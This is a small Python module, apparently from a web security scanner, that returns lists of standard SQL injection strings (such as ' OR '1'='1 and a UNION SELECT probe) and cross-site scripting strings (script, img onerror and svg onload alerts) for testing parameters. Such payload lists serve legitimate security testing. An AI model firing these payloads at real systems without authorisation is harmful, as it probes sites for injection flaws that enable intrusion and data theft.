"""Payload sets for parameter testing."""


def sqli():
    return ["'", "''", "' OR '1'='1", "1' AND '1'='2", "1' OR 1=1--",
            "1; SELECT 1", "') OR ('1'='1", "1' UNION SELECT NULL--"]


def xss():
    return ['<script>alert(1)</script>', '"><script>alert(1)</script>',
            "<img src=x onerror=alert(1)>", "';alert(1);//",
            "<svg/onload=alert(1)>"]
